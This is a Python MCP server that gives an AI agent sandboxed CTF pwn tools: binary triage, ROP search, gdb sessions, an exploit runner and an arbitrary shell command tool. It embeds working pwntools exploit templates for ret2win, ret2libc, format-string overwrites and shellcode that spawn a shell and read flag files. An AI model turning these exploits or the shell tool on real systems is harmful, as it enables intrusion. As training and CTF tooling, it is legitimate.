#!/usr/bin/env python3
"""pwn-mcp: an MCP server that runs CTF pwn tooling inside a sandbox (container or VM).

Transports:
  stdio  - for a Claude Code running on the same machine (docker run -i ...)
  http   - for a Claude Code on another machine; requires PWN_MCP_TOKEN (Bearer auth)

Every file argument is resolved inside PWN_MCP_WORKDIR; nothing outside it is read or written.
"""
from __future__ import annotations

import argparse
import base64
import hmac
import os
import re
import shlex
import signal
import subprocess
import uuid
from pathlib import Path

from mcp.server.mcpserver import MCPServer
from mcp.server.mcpserver.exceptions import ToolError

WORK = Path(os.environ.get("PWN_MCP_WORKDIR", "./work")).resolve()
WORK.mkdir(parents=True, exist_ok=True)
MAX_OUT = int(os.environ.get("PWN_MCP_MAX_OUTPUT", "20000"))
MAX_TIMEOUT = int(os.environ.get("PWN_MCP_MAX_TIMEOUT", "300"))
FLAG_RE = re.compile(os.environ.get("PWN_MCP_FLAG_RE", r"[A-Za-z0-9_]{2,24}\{[^}\n]{1,200}\}"))
ALLOWED_TARGETS = {t.strip() for t in os.environ.get("PWN_MCP_ALLOWED_TARGETS", "").split(",") if t.strip()}
MAX_GDB_SESSIONS = 4

mcp = MCPServer(
    "pwn-mcp",
    instructions=(
        "CTF binary exploitation tools running in a sandbox. Upload challenge files with upload_file, "
        "triage with binary_info, find offsets with crash_offset, debug with gdb_*, then write an exploit "
        "(exploit_template) and run it with exploit_run. Use exec only for what no other tool covers. "
        "Paths are relative to the sandbox work directory."
    ),
)


# ---------------------------------------------------------------- helpers
def tool(fn):
    """Register fn as an MCP tool; report its failures to the model with their reason."""
    import functools

    @functools.wraps(fn)
    def wrapper(*a, **kw):
        try:
            return fn(*a, **kw)
        except ToolError:
            raise
        except Exception as e:  # noqa: BLE001 - every failure goes back to the model as text
            raise ToolError(f"{type(e).__name__}: {e}") from e

    return mcp.tool()(wrapper)


def wpath(p: str, must_exist: bool = True) -> Path:
    """Resolve p inside WORK; refuse anything that escapes it."""
    path = (WORK / p).resolve() if not os.path.isabs(p) else Path(p).resolve()
    if path != WORK and WORK not in path.parents:
        raise ValueError(f"path {p!r} is outside the work directory")
    if must_exist and not path.exists():
        raise FileNotFoundError(f"{p} does not exist in the work directory")
    return path


def rel(path: Path) -> str:
    return str(path.relative_to(WORK))


def clip(data: bytes | str) -> str:
    text = data.decode("utf-8", "backslashreplace") if isinstance(data, bytes) else data
    if len(text) <= MAX_OUT:
        return text
    half = MAX_OUT // 2
    return f"{text[:half]}\n... [{len(text) - MAX_OUT} chars cut] ...\n{text[-half:]}"


def _limits() -> None:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
    resource.setrlimit(resource.RLIMIT_FSIZE, (256 << 20, 256 << 20))


def run_proc(argv: list[str], *, stdin: bytes | None = None, timeout: int = 10, env: dict | None = None) -> dict:
    """Run argv in WORK with a timeout; kill the whole process group on timeout."""
    timeout = max(1, min(timeout, MAX_TIMEOUT))
    proc = subprocess.Popen(
        argv, cwd=WORK, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
        start_new_session=True, preexec_fn=_limits, env={**os.environ, **(env or {})},
    )
    timed_out = False
    try:
        out, err = proc.communicate(stdin, timeout=timeout)
    except subprocess.TimeoutExpired:
        timed_out = True
        os.killpg(proc.pid, signal.SIGKILL)
        out, err = proc.communicate()
    rc = proc.returncode
    return {
        "returncode": rc,
        "signal": signal.Signals(-rc).name if rc is not None and rc < 0 else None,
        "timed_out": timed_out,
        "stdout": clip(out),
        "stderr": clip(err),
    }


def input_bytes(text: str | None, hex_data: str | None) -> bytes:
    if hex_data:
        return bytes.fromhex(hex_data)
    return (text or "").encode("latin-1", "backslashreplace")


# ---------------------------------------------------------------- files
@tool
def upload_file(name: str, content_b64: str, executable: bool = True) -> dict:
    """Write a file (base64 content) into the work directory, e.g. a challenge binary or libc."""
    path = wpath(name, must_exist=False)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(base64.b64decode(content_b64))
    if executable:
        path.chmod(0o755)
    return {"path": rel(path), "size": path.stat().st_size}


@tool
def download_file(path: str, max_bytes: int = 1 << 20) -> dict:
    """Read a file from the work directory as base64 (truncated to max_bytes)."""
    p = wpath(path)
    data = p.read_bytes()
    return {"path": rel(p), "size": len(data), "truncated": len(data) > max_bytes,
            "content_b64": base64.b64encode(data[:max_bytes]).decode()}


@tool
def list_files(subdir: str = ".") -> list[dict]:
    """List files under a work-directory folder."""
    base = wpath(subdir)
    return [{"path": rel(p), "size": p.stat().st_size, "exec": os.access(p, os.X_OK)}
            for p in sorted(base.rglob("*")) if p.is_file()][:500]


# ---------------------------------------------------------------- static analysis
DANGEROUS = ["gets", "strcpy", "strcat", "sprintf", "vsprintf", "scanf", "__isoc99_scanf", "printf",
             "fprintf", "read", "memcpy", "strncpy", "system", "execve", "popen", "mprotect", "free", "malloc"]
INTERESTING = re.compile(r"win|flag|shell|backdoor|secret|admin|system|exec|vuln", re.I)


@tool
def binary_info(path: str) -> dict:
    """Triage an ELF: arch, protections (checksec), libraries, interesting symbols and risky imports.
    Static only: the binary is not executed."""
    from pwn import ELF, context
    context.log_level = "error"
    p = wpath(path)
    elf = ELF(str(p), checksec=False)
    needed = run_proc(["readelf", "-d", str(p)])["stdout"]
    return {
        "file": run_proc(["file", "-b", str(p)])["stdout"].strip(),
        "arch": elf.arch, "bits": elf.bits, "endian": elf.endian, "static": elf.statically_linked,
        "protections": {"pie": elf.pie, "nx": elf.nx, "canary": elf.canary, "relro": elf.relro or "No",
                        "rwx_segments": bool(elf.rwx_segments)},
        "needed_libs": re.findall(r"Shared library: \[(.+?)\]", needed),
        "entry": hex(elf.entry),
        "risky_imports": sorted(f for f in DANGEROUS if f in elf.plt or f in elf.got),
        "interesting_symbols": {n: hex(a) for n, a in elf.symbols.items()
                                if a and INTERESTING.search(n) and not n.startswith(("got.", "plt."))},
        "writable_sections": {s.name: hex(s.header.sh_addr) for s in elf.sections
                              if s.name in (".bss", ".data", ".got", ".got.plt", ".fini_array")},
    }


_rop_cache: dict[str, list[str]] = {}


@tool
def rop_search(path: str, pattern: str = r"pop rdi ; ret|^ret$|syscall", limit: int = 40) -> dict:
    """Search ROP gadgets (ROPgadget) with a regex over the instruction text."""
    p = wpath(path)
    key = f"{p}:{p.stat().st_mtime}"
    if key not in _rop_cache:
        out = run_proc(["ROPgadget", "--binary", str(p)], timeout=120)["stdout"]
        _rop_cache[key] = [ln for ln in out.splitlines() if ln.startswith("0x")]
    rx = re.compile(pattern)
    hits = [ln for ln in _rop_cache[key] if rx.search(ln.split(" : ", 1)[-1])]
    return {"total_gadgets": len(_rop_cache[key]), "matches": len(hits), "gadgets": hits[:limit]}


@tool
def strings_search(path: str, pattern: str = "", min_len: int = 4, limit: int = 100) -> list[str]:
    """Printable strings in a file, optionally filtered by regex (offsets in hex)."""
    out = run_proc(["strings", "-a", "-t", "x", "-n", str(min_len), str(wpath(path))])["stdout"]
    rx = re.compile(pattern) if pattern else None
    return [ln.strip() for ln in out.splitlines() if not rx or rx.search(ln)][:limit]


# ---------------------------------------------------------------- dynamic
@tool
def run_binary(path: str, stdin_text: str = "", stdin_hex: str = "", args: list[str] | None = None,
               timeout: int = 5) -> dict:
    """Run a binary once with the given stdin (text, or raw bytes as hex) and report output and signal."""
    p = wpath(path)
    return run_proc([str(p), *(args or [])], stdin=input_bytes(stdin_text, stdin_hex), timeout=timeout)


@tool
def crash_offset(path: str, length: int = 512, prefix_text: str = "", timeout: int = 15) -> dict:
    """Send a cyclic pattern (after an optional prefix) and locate the saved-return-address offset.
    Uses gdb in batch mode; works for x86/x86-64 stack overflows."""
    from pwn import ELF, context, cyclic, cyclic_find
    context.log_level = "error"
    p = wpath(path)
    elf = ELF(str(p), checksec=False)
    inp = WORK / f".cyclic_{uuid.uuid4().hex[:8]}"
    inp.write_bytes(prefix_text.encode("latin-1") + cyclic(length) + b"\n")
    pc, sp = ("$rip", "$rsp") if elf.bits == 64 else ("$eip", "$esp")
    res = run_proc(["gdb", "-q", "-nx", "-batch", "-ex", "set pagination off",
                    "-ex", f"run < {shlex.quote(str(inp))}",
                    "-ex", f"printf \"PC=%#lx\\n\", {pc}",
                    "-ex", f"printf \"TOP=%#lx\\n\", *(unsigned long *){sp}", str(p)], timeout=timeout)
    inp.unlink(missing_ok=True)
    text = res["stdout"]
    sig = re.search(r"Program received signal (\w+)", text)
    vals = {k: int(v, 16) for k, v in re.findall(r"(PC|TOP)=(0x[0-9a-f]+)", text)}
    offset, source = -1, None
    for k in ("PC", "TOP"):  # x86-64 faults on `ret`, so the pattern sits at the stack top
        if k in vals:
            off = cyclic_find(vals[k] & 0xFFFFFFFF)
            if off >= 0:
                offset, source = off, k
                break
    return {"signal": sig.group(1) if sig else None, "pc": hex(vals["PC"]) if "PC" in vals else None,
            "offset": offset, "found_in": source, "prefix_len": len(prefix_text),
            "note": "offset counts from the start of the cyclic pattern (after the prefix)",
            "gdb_tail": text[-1500:]}


# ---------------------------------------------------------------- gdb sessions
_gdb: dict[str, object] = {}
GDB_PROMPT = r"\(gdb\) $"


@tool
def gdb_start(path: str, args: list[str] | None = None) -> dict:
    """Start a persistent gdb session on a binary. Then use gdb_cmd, e.g. 'break vuln', 'run < input.bin',
    'info registers', 'x/20gx $rsp'. Stop it with gdb_stop."""
    import pexpect
    if len(_gdb) >= MAX_GDB_SESSIONS:
        raise RuntimeError(f"at most {MAX_GDB_SESSIONS} gdb sessions; stop one first")
    p = wpath(path)
    child = pexpect.spawn("gdb", ["-q", "-nx", "--args", str(p), *(args or [])], cwd=str(WORK),
                          encoding="utf-8", codec_errors="backslashreplace", timeout=30, echo=False,
                          env={**os.environ, "TERM": "dumb"})
    child.expect(GDB_PROMPT)
    for c in ("set style enabled off", "set pagination off", "set confirm off", "set width 0", "set disassembly-flavor intel"):
        child.sendline(c)
        child.expect(GDB_PROMPT)
    sid = uuid.uuid4().hex[:8]
    _gdb[sid] = child
    return {"session_id": sid, "banner": clip(child.before)}


@tool
def gdb_cmd(session_id: str, command: str, timeout: int = 15) -> dict:
    """Run one gdb command in a session and return its output."""
    import pexpect
    child = _gdb.get(session_id)
    if child is None:
        raise KeyError(f"no gdb session {session_id}")
    child.sendline(command)
    try:
        child.expect(GDB_PROMPT, timeout=max(1, min(timeout, MAX_TIMEOUT)))
        return {"output": clip(child.before), "timed_out": False}
    except pexpect.TIMEOUT:
        child.sendintr()  # interrupt the inferior so the session stays usable
        try:
            child.expect(GDB_PROMPT, timeout=5)
        except pexpect.TIMEOUT:
            pass
        return {"output": clip(child.before or ""), "timed_out": True}


@tool
def gdb_stop(session_id: str) -> dict:
    """Kill a gdb session and its inferior."""
    child = _gdb.pop(session_id, None)
    if child is not None:
        child.terminate(force=True)
    return {"stopped": child is not None}


# ---------------------------------------------------------------- exploit loop
TEMPLATE_HEAD = '''#!/usr/bin/env python3
# usage: python3 {name} [EXE=./vuln] [REMOTE=1 HOST=x PORT=y] [GDB=1]
from pwn import *

exe = context.binary = ELF(args.EXE or {binary!r}, checksec=False)
context.log_level = "info"

def start():
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    if args.GDB:
        return gdb.debug([exe.path], gdbscript="break main\\ncontinue")
    return process([exe.path])

OFFSET = {offset}  # from crash_offset
io = start()
'''
TEMPLATES = {
    "ret2win": '''rop = ROP(exe)
ret = rop.find_gadget(["ret"])[0]          # stack alignment for movaps
win = exe.symbols.get("win")               # TODO: set the target function
io.sendline(flat({OFFSET: [ret, win]}))
io.sendline(b"cat flag*; cat /flag*")
print(io.recvall(timeout=2).decode(errors="replace"))
''',
    "ret2libc": '''libc = ELF(args.LIBC or exe.libc.path, checksec=False)
rop = ROP(exe)
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
io.sendline(flat({OFFSET: [pop_rdi, exe.got["puts"], exe.plt["puts"], exe.symbols["main"]]}))
leak = u64(io.recvline_contains(b"\\x7f", timeout=3).strip()[-6:].ljust(8, b"\\0"))  # TODO: adjust parsing
libc.address = leak - libc.symbols["puts"]
log.success(f"libc @ {hex(libc.address)}")
binsh = next(libc.search(b"/bin/sh\\0"))
io.sendline(flat({OFFSET: [ret, pop_rdi, binsh, libc.symbols["system"]]}))
io.sendline(b"cat flag*; cat /flag*")
print(io.recvall(timeout=2).decode(errors="replace"))
''',
    "fmtstr": '''FMT_OFFSET = 6                              # TODO: find with %p probes or FmtStr
target, value = exe.got["puts"], exe.symbols.get("win", 0)
io.sendline(fmtstr_payload(FMT_OFFSET, {target: value}, write_size="short"))
io.sendline(b"cat flag*; cat /flag*")
print(io.recvall(timeout=2).decode(errors="replace"))
''',
    "shellcode": '''sc = asm(shellcraft.sh())
buf_addr = 0x0                              # TODO: address of the buffer (needs NX off)
io.sendline(flat({0: sc, OFFSET: buf_addr}))
io.sendline(b"cat flag*; cat /flag*")
print(io.recvall(timeout=2).decode(errors="replace"))
''',
}


@tool
def exploit_template(kind: str, binary: str, offset: int = 0, name: str = "") -> dict:
    """Write a pwntools exploit skeleton (kind: ret2win | ret2libc | fmtstr | shellcode) next to the binary.
    Fill in the TODOs, then run it with exploit_run."""
    if kind not in TEMPLATES:
        raise ValueError(f"kind must be one of {sorted(TEMPLATES)}")
    b = wpath(binary)
    out = wpath(name or f"exploit_{kind}.py", must_exist=False)
    out.write_text(TEMPLATE_HEAD.format(name=rel(out), binary="./" + rel(b), offset=offset) + TEMPLATES[kind])
    return {"path": rel(out), "content": out.read_text()}


@tool
def exploit_run(script: str, target: str = "local", exe: str = "", timeout: int = 30,
                extra_args: list[str] | None = None) -> dict:
    """Run a pwntools exploit script. target is 'local' or 'host:port' (remote targets must be listed in
    PWN_MCP_ALLOWED_TARGETS). Reports output and any flag-looking strings."""
    s = wpath(script)
    argv = ["python3", str(s)]
    if exe:
        argv.append(f"EXE={wpath(exe)}")
    if target != "local":
        host, _, port = target.rpartition(":")
        if not host or not port.isdigit():
            raise ValueError("target must be 'local' or 'host:port'")
        if target not in ALLOWED_TARGETS and host not in ALLOWED_TARGETS:
            raise PermissionError(f"{target} is not in PWN_MCP_ALLOWED_TARGETS")
        argv += ["REMOTE=1", f"HOST={host}", f"PORT={port}"]
    argv += [a for a in (extra_args or []) if re.fullmatch(r"[A-Z_]+=[^\s]*|[A-Z_]+", a)]
    res = run_proc(argv, stdin=b"", timeout=timeout, env={"PWNLIB_NOTERM": "1"})
    res["flags"] = sorted(set(FLAG_RE.findall(res["stdout"] + res["stderr"])))
    return res


# ---------------------------------------------------------------- escape hatch
@tool
def exec_command(command: str, timeout: int = 30) -> dict:
    """Run a shell command in the work directory (inside the sandbox). Prefer the dedicated tools;
    use this for anything they do not cover (pip install, quick scripts, objdump, ...)."""
    return run_proc(["bash", "-c", command], timeout=timeout)


# ---------------------------------------------------------------- entry point
def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--transport", choices=["stdio", "http"], default="stdio")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8765)
    a = ap.parse_args()
    if a.transport == "stdio":
        mcp.run("stdio")
        return

    token = os.environ.get("PWN_MCP_TOKEN", "")
    if len(token) < 16:
        raise SystemExit("http transport needs PWN_MCP_TOKEN (16+ chars)")
    import uvicorn
    from mcp.server.transport_security import TransportSecuritySettings
    from starlette.responses import JSONResponse

    # Bearer auth replaces Host-header checks: a DNS-rebinding page cannot add the Authorization header.
    app = mcp.streamable_http_app(
        max_request_body_size=64 << 20,
        transport_security=TransportSecuritySettings(enable_dns_rebinding_protection=False),
    )
    expected = f"Bearer {token}".encode()

    async def auth(scope, receive, send):
        if scope["type"] == "http":
            got = dict(scope["headers"]).get(b"authorization", b"")
            if not hmac.compare_digest(got, expected):
                return await JSONResponse({"error": "unauthorized"}, status_code=401)(scope, receive, send)
        return await app(scope, receive, send)

    uvicorn.run(auth, host=a.host, port=a.port, log_level="warning")


if __name__ == "__main__":
    main()
